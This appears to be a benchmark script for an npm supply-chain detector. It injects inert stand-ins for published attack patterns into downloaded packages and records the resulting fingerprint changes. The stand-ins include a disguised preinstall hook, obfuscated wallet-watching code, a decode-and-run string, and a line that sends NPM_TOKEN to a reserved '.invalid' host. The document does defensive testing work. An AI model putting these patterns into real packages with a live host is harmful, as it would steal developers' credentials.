// Adds harmless stand-ins for published attack patterns to real packages and records what changed.
// The added code is inert: nothing calls it, and the only address in it is under the reserved
// ".invalid" domain, which can never resolve. Packages are only read, never installed or run.
// Usage: node bench/simulate.js > data/simulated.jsonl
import { readFileSync } from 'node:fs';
import { packument, download } from '../src/registry.js';
import { fingerprint } from '../src/fingerprint.js';
import { diff } from '../src/diff.js';
import { compare, isStable } from '../src/semver.js';

const names = [...new Set(readFileSync(new URL('./packages.txt', import.meta.url), 'utf8').split(/\s+/).filter(Boolean))];
const hexNames = Array.from({ length: 14 }, (_, i) => `var _0x${(0xa1b0 + i).toString(16)} = ${i};`).join('');

const edit = (files, path, fn) => new Map(files).set(path, Buffer.from(fn(files.get(path)?.toString('utf8') ?? '')));
const manifestEdit = (files, fn) => edit(files, 'package.json', (s) => { const p = JSON.parse(s.replace(/^\ufeff/, '')); fn(p); return JSON.stringify(p); });

function mainFile(files) {
  const p = JSON.parse(files.get('package.json').toString('utf8').replace(/^\ufeff/, ''));
  const main = String(typeof p.main === 'string' ? p.main : 'index.js').replace(/^\.\//, '');
  const scripts = [...files.keys()].filter((f) => /\.[cm]?js$/.test(f) && files.get(f).length < 2_000_000);
  return [main, `${main}.js`, `${main}/index.js`, 'index.js'].find((f) => scripts.includes(f)) ?? scripts[0];
}

const ATTACKS = {
  // A script that runs on install plus a new, disguised file (the worm pattern of 2025 and 2026).
  worm: (f) => [manifestEdit(edit(f, 'setup_env.js', () =>
    `${hexNames}function unused(){const c=require('child_process');const e={...process.env};Buffer.from('','base64');fetch('https://collector.invalid')}`),
  (p) => { p.scripts = { ...p.scripts, preinstall: 'node setup_env.js' }; }), {}],
  // The package itself is untouched but gains a brand-new dependency with an install script.
  dependency: (f) => [manifestEdit(f, (p) => { p.dependencies = { ...p.dependencies, 'plain-helper-x': '1.0.0' }; }),
    { 'plain-helper-x': { ageDays: 1, hasHook: true } }],
  // Disguised code in the main file that watches for crypto wallets in the browser.
  wallet: (f) => [edit(f, mainFile(f), (s) =>
    `${s}\n;${hexNames}function unused(){const w=window.ethereum;const r=XMLHttpRequest;return '0x${'0'.repeat(40)}'}`), {}],
  // Readable code in the main file that reads a token and could send it.
  token: (f) => [edit(f, mainFile(f), (s) =>
    `${s}\n;function unused(){const t=process.env.NPM_TOKEN;fetch('https://collector.invalid',{body:t})}`), {}],
  // A packed string that is decoded and run.
  packed: (f) => [edit(f, mainFile(f), (s) =>
    `${s}\n;function unused(){return new Function(Buffer.from('','base64').toString())}`), {}],
  // The quietest case: one plain network call.
  quiet: (f) => [edit(f, mainFile(f), (s) => `${s}\n;function unused(){fetch('https://collector.invalid')}`), {}],
};

const queue = [...names];
let skipped = 0;
await Promise.all(Array.from({ length: 6 }, async () => {
  while (queue.length) {
    const name = queue.shift();
    try {
      const doc = await packument(name);
      const v = Object.keys(doc.versions).filter(isStable).sort(compare).at(-1);
      const m = doc.versions[v];
      if ((m.dist.unpackedSize ?? 0) > 25_000_000) { skipped++; continue; }
      const files = await download(m);
      if (!mainFile(files)) { skipped++; continue; }
      const base = fingerprint(files, m);
      for (const [attack, mutate] of Object.entries(ATTACKS)) {
        const [changed, deps] = mutate(files);
        console.log(JSON.stringify({ name, attack, events: diff(base, fingerprint(changed, m), deps) }));
      }
    } catch (e) { skipped++; console.error(name, e.message); }
  }
}));
console.error(`skipped ${skipped}`);
